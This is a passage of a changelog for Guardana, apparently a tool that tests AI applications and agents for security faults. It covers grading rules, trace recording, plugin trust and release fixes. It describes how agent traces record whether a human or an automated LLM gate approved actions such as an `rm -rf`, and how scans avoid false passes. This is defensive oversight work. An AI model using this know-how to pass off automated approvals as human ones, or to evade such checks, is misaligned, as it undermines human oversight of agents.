  one that had checked the old, wrong behaviour, plus an inversion case proving the
  fix does not become "never validate/lock/explain anything"; a new
  `test_rules_cli.py` covers the listing command the same way. One more test in
  `test_plugin_trust_is_one_policy.py` runs every `--plugins`-taking command that
  can be exercised without a live endpoint or an external fixture and asserts that
  none of "does not register", "is gone" or "no installed catalogue" ever appears
  under `--plugins disabled`, plus a dedicated case for the warning's own
  formatting.

- **`examples/custom_rule`'s own `Target` did not implement the contract it
  declared.** `AcmePromptLibraryTarget` declared `Capability.READ_FILES` with no
  `FileReader` surface behind it — no `iter_files`, no `python_source`, no
  `unread_sources` — so `guardana.testing.assert_target_conforms` raised
  `TargetContractError`, and a real `Runner.run` over it recorded a
  `stage="capability"` error and, under the default `fail_on_error: true`, came
  back `indeterminate`. The example's two plugin rules failed the same contract
  from the other side: both checked `isinstance(target, ArtifactTarget)` and
  returned silently for anything else, so a `FileReader` that was not
  `ArtifactTarget` was skipped without a word — the same false green 0.22.0
  removed from the built-in rules. Nothing here caught either direction, because
  nothing in this package's own tests ever ran the `Runner` over the target or
  called the conformance kit the same release shipped. `AcmePromptLibraryTarget`
  now implements `FileReader`, with the same read-once source cache and
  `unread_sources` bookkeeping `ArtifactTarget` uses, and `HardcodedAcmeKeyRule`
  / `ApprovedModelRule` now check `isinstance(target, FileReader)` and raise
  `RuleError` instead of returning. Held by the new
  `test_prompt_library_target.py`, which runs `assert_target_conforms` and a real
  `Runner` over the target and asserts the built-in artifact rules — not just
  Acme's own — actually ran.

- **`examples/custom_rule` demonstrated "silence is never a pass" by being
  silent.** `docs/usage-rule-test.md` opens with `guardana rule test 'acme.*'` as
  its headline example; run it and none of the package's five rules — three YAML,
  two plugin — declared a single fixture, so the command reported five gaps and
  exited `2`. The verdict was correct and the example was the defect: the one
  package written to demonstrate the extension contract for every third party
  demonstrated the inconclusive-fixture requirement by never sampling it. Every
  rule now declares `fixtures:` (the three catalog YAML rules) or overrides
  `fixtures()` (the two plugin rules), each proving all three outcomes —
  `finding`, `clean`, and `inconclusive`. The inconclusive samples are real
  failures, not staged ones: an empty scripted reply for the YAML rules
  (`Exchange.reply_text` is `None` for blank content, so both the built-in
  `keyword` evaluator and Acme's own `acme.strict_refusal` decline rather than
  pass or fail), a dangling symlink for `HardcodedAcmeKeyRule` (a directory named
  like the target file would never have reached `iter_files` — `os.walk` sorts a
  directory into `dirnames`, not `filenames` — so that shape would have silently
  graded as a clean sample instead of an inconclusive one), and five bytes that
  fail the GGUF magic-number check for `ApprovedModelRule`. Both plugin rules'
  `_scan` also stopped treating an unreadable file as a silent `return`: an
  unreadable config or unparseable provenance now yields a `Finding` carrying an
  `inconclusive` `Verdict`, never a clean scan of something the rule never
  actually read. Held by the new `test_every_rule_is_sampled.py`, which asserts
  `verify_rules` proves every rule the package ships, and by the isolated
  `example-plugin` gate, which now installs `guardana-cli` and `guardana-report`
  alongside the package so `rule test` — a CLI command — is reachable in the
  environment that runs it.

- **`guardana.core.testing` exported sixteen doubles; the extension guide
  named five.** `GullibleAgentTransport`, both artifact builders beyond
  `build_gguf`, all four fake-credential helpers, `ScriptedMcpServer`, and the
  run-manifest pair (`manifest_for`, `FIXED_RUN_TIME`) were reachable from the
  package and named nowhere in `docs/extending.md` — a third party reading the
  guide to learn what the kit offers would not know most of it exists.
  "Testing your extension" now names all sixteen, one sentence each on what
  they stand in for rather than what their name already says, grouped into
  the five families the module itself groups them into (transports, artifact
  builders, fake credentials, the scripted MCP server, the run manifest).
  `docs/writing-rules.md`'s transport table gained the missing
  `GullibleAgentTransport` row and now says plainly which of the sixteen a
  rule author testing without a model does not need, pointing at the
  complete list instead of repeating it. Held by the new
  `test_testing_kit_is_documented.py`, which fails by name for any export
  `guardana.core.testing.__all__` grows that the guide does not mention.

- **Four more claims the build had quietly stopped agreeing with.**
  `SECURITY.md` named three entry-point groups a cycle after
  `guardana.taxonomies` became a fourth (0.19.0), and its `--no-plugins`
  section — renamed `` `--plugins`: the trust modes `` — claimed the flag
  "constructs an empty `Registry()` instead of calling `Registry.discover()`";
  cycle 0 made that false: `Registry.discover()` now runs in
  every trust mode, including `disabled`, and a refusal lands in
  `registry.load_errors` rather than being skipped by construction. The
  section now says where that refusal actually surfaces — folded into
  `errors` for `scan`/`probe`/`monitor`/`analyze-trace`/`baseline
  create`/`update`, printed as `warning: could not load rule — …` on stderr
  for the ten commands with no run report of their own (`plan scan`, `plan
  probe`, `rule test`, `rules`, `taxonomy`, `calibrate`, `target inspect`,
  `trace inspect`, `pack validate`, `pack lock`) — four of which (`rules`,
  `taxonomy`, `pack validate`, `pack lock`) go further and exit `2` outright
  once a restrictive mode is what emptied or unproved the answer, rather than
  only warning about it — and recommends `--plugins builtins` where it used
  to recommend the now-deprecated `--no-plugins`. `FEATURES.md` advertised
  "override built-ins" as something namespacing buys you, contradicted two
  sections later by its own description of a same-id conflict being refused
  rather than allowed to override anything — dropped in favor of naming what
  namespacing actually refuses. `CLAUDE.md` claimed its cost principle was
  "pinned by a benchmark"; the 0.22.0 audit explicitly rejected wall-clock
  benchmarking for cost (flaky on a loaded runner), so the sentence now names
  the two operation-count gates that actually pin it (`test_scan_cost.py`,
  `test_probe_cost.py`). And `CLAUDE.md`'s PEP 420 note claimed all five
  subpackages carry their own `__init__.py`; `guardana.cli` never has — an
  implicit namespace package one level down, which needs none since nothing
  else contributes to it.

## [0.22.0] - 2026-08-20 — a run that says what it measured, and an extension contract that is true

### Added

**A run now records what it *measured*, not only what was wrong.** Every channel a
run had — findings, unverified, errors, coverage shortfall — records a problem, so a
check that ran and was satisfied left nothing behind but its id. That is enough to
gate a build and not enough for the question everybody asks next: *did this get
better?* Fewer findings has three causes — the system improved, the test got weaker,
the sample changed — and a finding count cannot separate them.

`ScanResult.assessments` is the denominator that was missing. One entry per graded
case, **including the passes**, carrying what produced the verdict, the case's stable
identity, the dataset it came from, and — for a numeric reading — the value, its
unit, which way is better, and the bound applied on this run. Every built-in dynamic
rule records one per prompt, per scenario step and per trajectory; a rule that merely
reads a file records nothing, because "I looked and found nothing" is not a
measurement and hundreds of them would deflate every rate computed from the channel.

Four refusals are built into the shape. `inconclusive`, `error` and `skipped` are
statuses, never zeros, and are excluded from the denominator. `passed` is `null` for
an ungraded case and never `false`, because a judge that could not read a reply has
not observed a failure — and reading it as one makes a broken grader look like a
worsening model. `direction` is recorded rather than inferred, since a latency of 900
and a score of 900 do not move the same way. And `threshold` is recorded per run, so
a bound that moved cannot be read as a system that regressed.

`guardana diff` pairs the two runs case by case and prints the population the changes
happened in — and **refuses** to compare a case whose assessor or dataset changed,
counting it as incomparable instead. It adds no new way to fail a build: a case that
started failing already reaches the gate as a finding, and counting it twice would
make one event look like two in the channel this project is most careful about. The
gate gained exactly one refusal, in one direction — a run that recorded assessments
and measured **none** of them is `indeterminate`, because a suite whose judge stopped
answering produces no findings at all and would otherwise pass on a sample of zero.

Saved-run schema **6** (`assessments`, and `run.rules[].origin`), diff document
schema **2**. A version-5 run migrates forward with the channel empty and the origin
null — the first because no version-5 build could record one, the second because
`null` means unknown and inventing a likely answer is the one thing a migration must
never do. Design: `docs/design/assessment-channel.md`.

**The extension contract is real, and checkable.** `docs/extending.md` promised from
0.1 that a target declaring `READ_FILES` could run all nineteen artifact rules
unmodified, four lines below admitting there was "no fixed interface beyond the base
Target". Both could not be true. It was the promise that was false: every rule asked
`isinstance(target, ArtifactTarget)` — thirty-five such checks across the engine and
the rule packs — so a third-party target passed capability selection, was planned
into the run, and was rejected by every rule it reached. The scan came back clean on
a directory that plainly was not.

`guardana.core.target.protocols` gives each capability the surface it promises —
`FileReader`, `ChatEndpoint`, `ToolOfferingEndpoint`, `TraceReader`, `ToolListing`,
`AuthorizationInspector` — and every built-in rule now checks the protocol instead of
the class. A target that inherits nothing of Guardana's runs the built-in artifact
rules, and there is a test that proves exactly that.

Both directions are enforced. A target declaring a capability it has no surface for
is refused by the runner with one error naming the missing protocol, rather than
failing nineteen times in a row. A target that implements a surface and forgets to
*declare* it had no error at all — every rule needing it was skipped, the scan came
back green, and nothing distinguished that from a clean target. `guardana.testing.
assert_target_conforms` fails on both and ships in the package, because a conformance
kit somebody has to vendor is a conformance kit nobody runs. Design:
`docs/design/capability-protocols.md`.

### Fixed

**Any installed package could quietly replace a built-in rule, and the run's own
evidence could not show it.** `register_rule` was documented last-wins, as a feature.
The cost was the evidence: `rules_run` records the id, `Rule.digest()` hashes the
*declaration*, and `RuleRecord.version` — the one field that exists to tell two
providers apart — **had never been populated by anything, on any run ever written**.
A pack that copied a built-in's metadata and returned nothing therefore produced an
identical id, an identical digest, a null version, and a clean report naming the
check it had replaced. `guardana diff` could not see it either.

Three changes together. A different origin claiming a held id is refused, recorded in
`errors`, and fails the gate; identical origins still de-duplicate, which is the case
last-wins actually existed for (`rules.paths` and `--rules` over overlapping
directories). `guardana.*` is now *enforced* as reserved for installed distributions
rather than merely documented — code driving the registry directly is unaffected,
because there the caller is the origin and there is no supply chain to defend
against. And provenance travels from the entry point into the manifest, so a saved
run answers "which distribution supplied this rule, at which version" without access
to the machine that produced it.

**A pack whose fourth rule was malformed left three registered.** Provider loading
validated and registered item by item, so a partial failure produced a document that
listed rules from a pack it simultaneously reported as unloadable — two such runs
differ in coverage with nothing having changed in the system under test. One entry
point is now one transaction, by snapshot and rollback rather than by a pre-flight,
so a refusal added later stays atomic without needing a second implementation.

**`YamlRule.digest()`, `ScenarioRule.digest()` and `TrajectoryRule.digest()` raised
`TypeError` on every rule not parsed from a file.** `@dataclass(slots=True)` builds a
replacement class and discards the original, while the zero-argument `super()`
closure keeps pointing at the original — so `super().digest()` could never succeed.
It was reached only when the declaration digest was empty, which is exactly the
hand-built rule a test or a plugin assembles in code, so no fixture had one and the
error sat in the path the run manifest takes to record what ran.

**`compare_reports` silently dropped any channel added to a comparison.** It rebuilt
`RunDiff` field by field — the identical mistake `ScanResult.merged` was created to
prevent one layer down. Found by running the documented command and reading the
output, which is the third release in a row that has been the thing that found it;
there is now a test that asserts over the dataclass's own field list rather than a
hand-written set.

**Documentation told users to run images from a series twelve releases old.**
`deploy/docker-compose.yml`, `docs/deployment.md`, `docs/integrations.md` and the
collector's README all pinned `:0.9` while the packages shipped 0.21; `site/README.md`
pinned the Action at `v0.13` and `docs/maintainers/github-setup.md` at `:0.11`. Every
gate passed, because the release tooling rewrote pins from a hand-written list of
files and each of those was created after the list. The list is gone from both sides:
`bump_version.py` discovers pin-bearing files across the whole repository, and a test
asserts over the same discovery — a gate that scans a whitelist re-creates the hole it
exists to close. Two of the six stale pins were found by the new test, not by the
audit that prompted it.

**Documentation described shipped features in the future tense.**
`docs/product-status.md` said capability inspection, the plugin allowlist,
`guardana plan` and the request/cost/duration budgets "are **v0.7**" — through
fourteen releases in which all four shipped; `docs/safe-testing.md` carried a whole
"Coming in v0.7" section describing behaviour it documented as current two screens
below. The collector was described as having no lifecycle, no audit log and no
retention, all of which shipped in 0.11.0, and the dashboard's own footer called
itself unauthenticated fourteen lines under its Sign out button. All corrected, and a
test now fails on any page marking a milestone at or below the released version —
a promise about the future is the one kind of claim that is correct when written and
rots on a schedule nobody watches.

**`guardana/guardana@v0.21` did not pin the CLI it shipped with.** The Action's
`version` input defaulted to empty, and empty meant `uvx --from guardana-cli` — the
newest release on PyPI. A workflow pinned to a tag would therefore start running a
different engine, with different rules and a different exit-code contract, the day
the next version published. The default is now the Action's own version, rewritten by
the release tooling; `latest` is opt-in.

The same step expanded `$GUARDANA_ARGS` unquoted, so `--baseline "my baseline.yaml"`
split into two arguments and any `*` was glob-expanded against the runner's
workspace. Both change *what was scanned*, with no message anywhere. Arguments are
now split the way a shell splits them — quotes honoured, nothing globbed — and an
unbalanced quote fails the step rather than silently running a shorter command.

**Every external GitHub Action is pinned to a commit.** Eleven were on moving major
tags, including the ones inside `action.yml` that run in other people's pipelines
under Guardana's name, and the ones in `release.yml` that hold PyPI OIDC and GHCR
credentials. That is the supply-chain shape this project exists to flag in somebody
else's repository. Dependabot already updates them and keeps the version in a comment.

### Changed

**The parsers that read files an attacker chose are now property-tested.** The threat
model listed "the binary parsers are not fuzzed" as an open gap from v0.7 onward, and
example-based tests cannot close it: an example proves the case its author thought
of, and the case that matters is the length field one byte short of the file. Around
20 000 generated inputs per run across every extension a built-in rule opens, plus
the trace reader, asserting that nothing escapes but the declared error and that a
crafted length does not become a hang. The corpus of extensions is *measured* from
what the rules actually ask for rather than written down — which is how eight missing
ones were found the first time it ran.

**Critical paths have their own coverage floors.** One global 90% lets simple new
code pay for an untested parser: forty covered lines of CLI plumbing and forty
uncovered lines of GGUF header arithmetic average to the same number, and only one of
them reads a hostile file. `scripts/critical_coverage.py` adds per-area floors for
the parsers, the evidence contract, the gate, the registry, redaction and the
multi-tenant boundaries — a ratchet at the measured value, and a floor whose glob
matches nothing fails rather than reporting success about code it never saw.

### Fixed (release tooling)

**Cutting a release produced two Release runs and cost two approval clicks, every time
since 0.19.0.** The runbook — and `scripts/release.py` with it — pushed `main` and the
tag back to back, which starts CI and the publish concurrently. A red CI then leaves a
publish already waiting on the `pypi` gate, so cutting it short means cancelling,
fixing, re-tagging, and clicking approve a second time; the cancelled run stays in the
history looking like a failed release. 0.20.0 paid it twice.

The branch and the tag now go up as two steps with CI in between, and `release.py`
refuses to push the tag unless CI concluded green on the commit it just pushed — and
refuses just as firmly when it cannot check at all, because an unverified tag is the
thing being avoided. The release commit is then simply on `main`, pushed and
unpublished, which is a state worth being in.

## [0.21.0] - 2026-08-15 — an agent that writes its own trace, and says who approved what

### Added

**A trace can now be written one span at a time, by the agent that is producing it.**
`serialize_trace` renders a finished trace in one call, which is right for converting an
export and wrong for a producer: a live agent cannot buffer a session that runs for
hours, and a file that stops mid-session has to say so rather than look finished.
`guardana.core.trace.open_trace` writes the header first, appends and flushes each span,
and signs the file off on a clean exit. Reasoning and rejected options:
`docs/design/trace-producer.md`; how to use it:
[`docs/writing-an-integrator.md`](docs/writing-an-integrator.md).

Three of its refusals close a measured false green rather than tidying an API, and the
measurement corrected the plan. Four hand-built traces of the same unapproved refund,
graded by the released 0.20.0, put the leak somewhere other than where the roadmap said:
a producer that declares it records `approval` and never writes one does **not** pass —
the rule declines and a contract assertion reports a finding. A producer that declares
`effects` and never writes one gets `✓ No findings.` and exit `0` over an execution that
moved money, because the effect-shaped rules iterate the effects and an empty list is a
loop that does not run. So the writer derives an effect from a recorded tool call
through the integrator's sink map, refuses an unmapped tool the producer itself marked
`mutates: true`, refuses a block for a dimension nobody declared, and reads every span
back through the real parser before it reaches the file.

**A trace can say where it ends.** `TraceTruncation.UNTERMINATED` has been in the model
since 0.14 and nothing has ever produced it: the header is written first and cannot be
amended, so a crashed producer left a file indistinguishable from a finished one, and
every rule that found nothing reported a pass over an execution it saw half of. A header
may now declare `"terminated": true` and close with a
`{"guardana_trace_end": 3, "spans": N}` record. A missing footer reads as
`unterminated`; a count that does not match reads as the new `records_lost`, because a
footer that only said "I finished" would certify a file whose middle a log shipper had
dropped. The promise is opt-in: a file that declares nothing reads exactly as it always
did, since turning every existing trace into a decline would be a migration rather than
a safety improvement.

**An approval says whether a *person* granted it.** `Approval.approver_kind` is `human`
or `automated` — and has no member for "unrecorded", which is the field being absent. An
agent framework's own gate returning "approved" is a policy decision by software;
recording it as human oversight satisfied an `approvers: ["human:*"]` contract while
nobody ever saw the action, and that convention was a glob over a free string an
integrator typed by hand. A contract's `approvers` list now globs `kind:approver`, so
every contract already written keeps working and now means what it says, and an older
file spelling the convention into the name is read as the structure it always stood for.

**A producer that is not a process.** `resume_trace` creates a session's file on its
first event and continues it on every later one, so an agent whose hooks are *commands*
rather than callbacks can record: the header, the spans and the footer are written by
processes that never meet, and `open_trace` would truncate the file on each of them.
Signing off became a separate act from letting go of the file — `finish()` writes the
footer, `close()` releases the handle — because a writer that signed off whenever it
closed would make the first tool call of every out-of-process session look like the end
of one.

Two things the crash case forced with it, both of which were false greens on their own:
**a line torn off by a producer killed mid-write no longer costs the whole file** — the
reader refused it outright, so a crashed producer's trace, the case `unterminated` exists
for, could not be graded at all; it is now counted as unreadable, reported by line
number, and the execution around it still grades. And **an unreadable record now makes a
rule decline**: `truncated` says where a file stopped and said nothing about a record
that arrived and could not be interpreted, so a signed-off file with a torn line in the
middle graded clean.

**A false-alarm gate, on a repository that looks like somebody's.** The dogfood scan
proves Guardana finds nothing in Guardana and says nothing about noise, because this
repository does not look like the ones people point a scanner at — and a team that
excludes a noisy scanner has an organisation-level fail-open. `proving_ground.py` builds
a small AI application in code where every file is labelled: seven **plants** naming the
rule that must fire, fifteen **decoys** saying why each looks like a finding and is not
(AWS's documented example key, a docstring warning against `trust_remote_code=True`, a
test fixture's fabricated token, a plaintext URL nothing fetches), and an alarm on
anything unlabelled fails the gate by name. Building it found one real coverage limit —
a plaintext URL reaching a fetch through a module constant is not seen — which is
recorded as a labelled **gap** rather than left out, with a test that fails the day it
closes so the label gets moved.

**`examples/hermes_integrator/`** is the guide's proof: a Hermes plugin that records each
agent session as a trace, written against `hermes-agent` 0.19.0 and verified by loading
it through Hermes' own plugin manager. It exists to demonstrate one distinction. Hermes
has three approval surfaces, and the third is an auxiliary LLM auto-approving low-risk
commands; the same `rm -rf` approved at a terminal passes a contract demanding a person
and the one approved by the model does not. It is an example rather than an integration
this project carries — pinned, dated, and deliberately out of CI, because a green build
here must never depend on somebody else's release.

### Changed

**The trace schema is v3** ([`schemas/trace-v3.schema.json`](schemas/trace-v3.schema.json)),
adding `approver_kind` to an approval and `terminated` plus the footer record to the
file. v1 and v2 files read unchanged, and `trace-v2.schema.json` stays published and
pinned: a third party writing against it keeps the contract they built on.

### Fixed

**A run in which every check declined reported `pass` and exited `0`.** Found by
running the released 0.20.0 against an endpoint that answers every request with an
empty message — a rate-limited gateway, a content filter and a wrong model name all
produce exactly that. Twenty-three checks, every one of them reporting it could not
grade, and the saved run recorded `gate: pass` for a collector to store.

The engine has had an unconditional guard for this since 0.7 — "nothing was
verified, so a pass would be a confident all-clear on a target nothing looked at" —
and it counted **executions**: a rule that ran and declined cleared it exactly like a
rule that ran and concluded. It now asks whether anything reached a verdict.
`fail_on_inconclusive` is unchanged and still opt-in, because it answers a different
question: *some* checks going dark is a preference, and a run with nothing to show
is not one. A run where at least one check concluded still exits `0`.

Three checks were also awarding a pass for silence, which is why the guard above had
something to clear in the first place:

- `guardana.output.secrets` scanned a blank reply, found no secret in it, and
  reported a clean output. `Exchange.reply_text` has treated a blank turn as silence
  for every evaluator since 0.12; this rule reads the raw string and never asked.
- `guardana.agent.excessive_tool_use` read "no destructive tool was called" off a
  reply that carried no text and no call at all. Restraint and silence leave the
  same trace, and only one of them is a model demonstrating judgement.
- the `tool_call` evaluator — and so `guardana.agent.tool_argument_scope` — graded a
  run in which the model never said or did anything as "stayed within the tools the
  task called for".

The same false green is closed in the report itself: the human renderer had four
ways of denying its own tick and now has a fifth, and JUnit no longer renders a
suite of nothing but `<skipped>` as `failures="0" errors="0"`, which every dashboard
draws green.

**SARIF called an invocation successful over a run whose coverage was demanded and
missing.** Found while closing the above, and older than it. `executionSuccessful`
exists — in its own words — to stop a viewer reading an empty result list as a clean
run, and it asked about two of the four reasons a run is not entitled to a verdict:
a check that could not run, and a run cut short. A dimension named in
`trace.require`, or one a security contract assertion needs, is the one channel with
no `fail_on_*` switch in front of it anywhere else in this codebase, and in SARIF —
the format a code-scanning dashboard reads — it produced `executionSuccessful: true`
with no results. Both that and the run-verified-nothing case are now false, each
with a notification saying which evidence was missing, because a red mark with no
reason is a channel people learn to skip.

**A one-letter typo in a baseline turned a lapsed waiver into a permanent one.**
`expries:` instead of `expires:` — the key was read as absent, the waiver never
lapsed, `guardana baseline verify` reported it "still active" and exited `0`, and a
scan went on waiving a hardcoded secret whose acceptance had run out seven months
earlier. Unknown keys are now refused, at the top level and inside a waiver.

Every other hand-written document here already refused them: a profile, a YAML rule,
a trace span, a contract assertion and a pack manifest all name the key and stop. The
baseline is the one document whose whole job is to stop a gate firing, and it was the
one reading around a typo — while the loader immediately below it refuses an
unreadable *date* for precisely this reason, in a comment saying so.

**`guardana pack lock --check` never compared `extension_api`.** The field is
required on read, with a stated reason — "a lock that does not say which contract it
was taken against cannot be compared against a build that implements a different
one" — and nothing compared it. A lock taken against another extension contract
reported "1 pack(s) match" and exited `0`. It is now refused with exit `3` and one
sentence, rather than reported as drift: `Rule.digest()` covers the fields of
`RuleMeta`, so a moving contract would flag every rule as `changed` with a detail
naming the wrong cause.

**The gate that reads the persisted-schema inventory off the source could not see
the baseline.** It looked for constants named `*_SCHEMA_VERSION`; the baseline's is
`BASELINE_VERSION`, so the one document with no round-trip test was also the one
document invisible to the test that exists to notice that — for four releases, while
the 1.0 entry criteria named it as a published schema in writing. The inventory is
now every module-level `*VERSION` constant, and each is either gated or recorded as
not-a-document with a reason. The baseline has its round-trip gate.

## [0.20.0] - 2026-08-12 — the pack author's last mile, and every persisted document read back

### Added

**`guardana pack lock` — a pin over what a check *is*, not over what its package is
called.** The last open item of the extension-author tooling, and the reason it
waited: a lock over distribution versions is not a lock for this project.
`Rule.digest()` has existed since 0.6 precisely so that "the same rule" means more
than "the same package version" — a pack can sharpen a corpus, widen a prompt set or
swap an evaluator inside one patch release, and every one of those changes what a
run tests while the version string says nothing moved.

So three things are pinned three ways, and the file says which is which: rules by
their hashed declaration, evaluators and targets by id (Python has no declaration to
hash, and inventing a digest from a class name would claim a detection it does not
have), catalogues by a digest over the references a pack registers. The distribution
version sits beside all of it as the coarse pin covering what none of the others can.
`guardana pack lock --check` is the CI half, and it never writes: a check that
created the file it was asked to compare against would pass on every first run.

Drift is reported in both directions. A rule that vanished is coverage a team still
believes they have; one that appeared is a check nobody reviewed running against
production. Extensions from a package that declares no manifest are recorded as
`unlocked` and said out loud, because a lock silent about them would read as a fully
pinned repository that is not one.

**Pack manifest schema 2: `provides.taxonomies`.** `guardana.taxonomies` has been
one of the four extension groups since 0.1 and got its first registrant in 0.19.0 —
but a pack could register a control catalogue and its manifest had **nowhere to say
so**, which left `pack validate` blind to a whole category. A pack shipping *only* a
catalogue could not write a valid manifest at all: `provides:` had to list something,
and none of the three things it could list were what that pack shipped. It was also
never discovered, because the group was missing from the list discovery walks.

A schema 1 manifest still loads, migrated forward **in memory** and never by
rewriting the author's file, and `pack validate` now prints that it happened. A
schema 1 manifest that names `taxonomies:` is refused: a key invented after the
version that names it is a manifest whose own `schema_version` no longer describes
it.

**A Product Hunt link on the landing page, drawn rather than fetched.** Their
official badge is an `<img>` from `api.producthunt.com`, and the site's
`img-src 'self' data:` refuses it. The mark is inline SVG instead, because relaxing
a policy visitors can check — and that `docs/design/documentation-site.md` treats as
a product claim — to render one badge is a bad trade. A test fails if anybody ever
takes the other route.

### Fixed

**A pinned MCP manifest recorded which server it was approved for, and the reader
threw that field away.** Pointing `--mcp-pin` at another server's file — a
copy-paste, a wrong path in CI, a repository holding pins for several servers —
produced a full comparison against a manifest nobody had approved for that server.
Where the tool names lined up it produced a **clean pass**: a rug-pull check
reporting "nothing changed" about a server nobody ever approved, which is the exact
false green that check exists to make impossible. A pin whose server does not match
the target, or which names no server at all, is now `inconclusive` — never a finding,
because the server may be perfectly intact, and never a pass.

**A re-read run said the target metered nothing.** `load_report` rebuilt seven of
`ScanResult`'s nine channels and silently defaulted `usage` and `protocols`, so a run
that made 42 requests and negotiated MCP `2026-07-28` came back claiming no target
counted and no protocol was spoken. Both are recorded in the manifest and are now
read back from it.

**The example pack's own tests built "what is registered" from three extension groups
out of four**, so once its manifest declared the control catalogue it registers,
`check_pack` accused it of promising something it does register. A false red, which
this project treats exactly as seriously as a false green: a validator that accuses a
pack of a fault it does not have is a validator somebody turns off. It is the same
hole `guardana.targets` had for a release, in the same file, one group over.

**The gate that should have caught that returned green locally, because uv served a
stale wheel.** `uv run --isolated --with ./examples/custom_rule` rebuilds nothing when
it holds a cached wheel for that directory, and the data files inside it — the pack
manifest, the YAML rules — are precisely what a change to the extension contract
touches. `--refresh` and `--refresh-package` were both measured and both returned the
stale wheel; only `--no-cache` rebuilds. The documented gate in `CLAUDE.md` and the CI
job now carry it, with the reason. Second time a cache has made this repository's
local gate disagree with CI, after the `.ruff_cache` entry in 0.19.0.

**A dead property and two unexercised branches in the documentation-site
generator.** `Page.depth` was used by nothing; `render.split_heading`'s
link-in-a-heading branch and `build._tables`' substitution had no test between them.
The first is gone, the other two are covered — including the fact that wrapping
tables by substituting on `<table>` is safe *only* because the parser escapes raw
HTML, which nothing had written down.

### Changed

**Every versioned document now has a round-trip gate, and the list is read off the
source.** Twelve persisted schemas shipped and exactly one was gated that way. The
other eleven were covered the way the failing one had been — the writer's tests
asserting what it wrote, the reader's asserting what it read, both correct about
their own half and neither able to see a field that fell between them. That is how
`calibration` was lost in 0.18 and `deployment` in 0.19, and how `usage` above was
lost in this one.

Each gate writes a document, reads it back, compares every field walked off the
dataclass, and then **deletes each key in turn and requires the reader to notice** —
a key whose removal changes nothing is a key nothing reads. A meta-gate parses the
source for `*_SCHEMA_VERSION` constants, so a new persisted document arrives failing
until its gate exists. The collector envelope is walked across the package boundary
it lives on, engine to collector and into both stores.

## [0.19.1] - 2026-08-11 — the gate lied about itself

**`v0.19.0` was tagged and never published.** Its CI was red on an import-ordering
lint, so the release run was cancelled before it could reach PyPI rather than
publishing from a commit that failed its own gate. `0.19.1` is that release plus
this fix; nothing else moved. The tag stays where it is — a pushed tag is not
rewritten here, and a version number is cheaper than a rewritten history.

### Fixed

**A stale `.ruff_cache` entry made the local gate green while CI was red.** The
lint gate answered from a cached result for a file whose imports had since been
rewritten — so `uv run ruff check .` reported success on exactly the code CI
refused. Same family as the `__pycache__` trap: a cache that keys on something
coarser than what changed will eventually tell you what you want to hear.

The ordering itself was ambiguous, which is why it could differ at all: whether
`sitegen` is a first-party module decides which block its import belongs in, and
nothing had said. `[tool.ruff] src` now declares it, so the answer is a decision
rather than an inference that can vary by machine.

## [0.19.0] - 2026-08-11 — documentation that is generated, and two documents read back wrong

### Added

**Documentation on guardana.dev, generated from the prose and the registry.**
`scripts/build_site.py` renders `docs/**.md` plus `docs/generated/rules.json` into
`site/docs/` — 190 pages, no build step in Cloudflare, nothing hand-edited. The
header's **Docs** link finally points at documentation instead of at the GitHub
README, which is the open item `site/README.md` has carried since the domain was
parked. Reasoning and the alternatives that lost:
`docs/design/documentation-site.md`.

The page worth building is the **rule explorer**. Every rule has a page — severity,
surface, impact, declared request budget, required capabilities, the goal its own
expectation states, and its framework mapping with the edition spelled out — and
every filter is a *pre-rendered page*: by family, surface, severity, impact, cost,
framework, and each of the 52 framework entries. It is the one page a competitor
cannot copy without also having the rules, and because it is generated it cannot go
stale the way this project's landing page once did.

**Filtering is navigation because `script-src 'none'` is a product claim.** The site
tells visitors a security vendor's own pages run nothing and reach nothing, and that
is checkable in devtools rather than asserted in prose — so the filter space is
rendered ahead of time instead of being scripted. A test reads the built pages and
refuses a script tag, an inline handler or a `javascript:` URL anywhere; a second
pins `connect-src 'none'`. Free-text search over the prose is the one thing this
cannot do, and the design document says it is the only reason worth revisiting the
policy for.

- **Frontmatter on every documentation page** (`title`, `nav_order`, `summary`,
  `status`) and **a build that refuses a page without it**. Inferring a title from a
  filename or a first heading is free and silently reorders the navigation the day
  somebody retitles a page.
- **`docs/generated/rules.json`**, emitted by `generate_docs.py` from the same
  registry walk that writes `rule-catalog.md` — one walk, two renderings, and a test
  comparing them, so the explorer cannot drift from the catalogue.
- **Every internal link checked after rendering, anchors included.**
  `test_docs_consistency.py` checks `.md` targets in markdown; what ships is HTML,
  where the target has been rewritten and every anchor regenerated. That check found
  four links in the shipped documentation pointing at an anchor that did not exist.

### Fixed

**A saved run's `deployment` block was written on every run and read back on none.**
`manifest_to_dict` serialized all eight fields — which AI system, which environment,
which deployment, commit, image digest, model digest, model name, model revision —
and `manifest_from_dict` never rebuilt them. `guardana run inspect --format json`
therefore re-rendered a run against production as a run against nothing, and any
consumer holding a loaded manifest lost what the evidence was about.

Same shape as the `calibration` defect 0.18.1 fixed, and it survived for the same
reason: the serializer's tests assert what it writes, the loader's tests assert what
it reads, and both were right about their own half. **No gate went through both
doors in one trip, so now one does** — `test_manifest_round_trip.py` enumerates the
fields off the dataclass, writes, reads, and compares each one; then deletes every
key the document carries in turn and requires the reader to notice.

**`guardana taxonomy` listed the built-in catalogues and called it what is
installed.** The command runs discovery first, and its own comment says a listing
showing only the built-ins "would tell them their pack is not installed when it is"
— and then it printed only the built-ins. A company that registered its own control
catalogue ran the one command that confirms what is installed and was told, in
effect, that it is not. Package-registered references now appear in their own
section, and in `--format json` with `"digest": null`, because a package registers
references rather than a catalogue file and inventing a digest would claim a
provenance nobody has.

It survived because **nothing had ever registered through `guardana.taxonomies`**.
The group has been documented in `README.md`, `FEATURES.md` and
`docs/usage-taxonomy.md` while `entry_points(group="guardana.taxonomies")` returned
an empty list — precisely the state `guardana.targets` was in when 0.18.0 shipped
`pack validate` accusing every pack with a target. `examples/custom_rule` now
registers a control catalogue and maps a YAML rule to `ACME-14`, so the reference
resolves only because discovery registered the taxonomy first. All four entry-point
groups now have a real registrant; there is no fifth.

## [0.18.1] - 2026-08-11 — six things the audit of 0.18.0 found

Audited by running the release rather than reading it. Three of the six could only
have been found that way: the suite was green, the types checked, and the documents
were being written correctly and read wrongly.

### Fixed

**`pack validate` accused every pack that ships a `Target` — a false red.** The
manifest accepts `provides.targets`, and the command built its "what is registered"
set from rules and evaluators only. Any pack declaring a target was told it declares
something it does not register. This project treats a false red exactly as seriously
as a false green: a validator that accuses a pack of a fault it does not have is a
validator somebody turns off, and then it protects nothing.

It survived because **nothing in this repository had ever registered a target**.
`guardana.targets` has been in the entry-point contract table since 0.1 with no
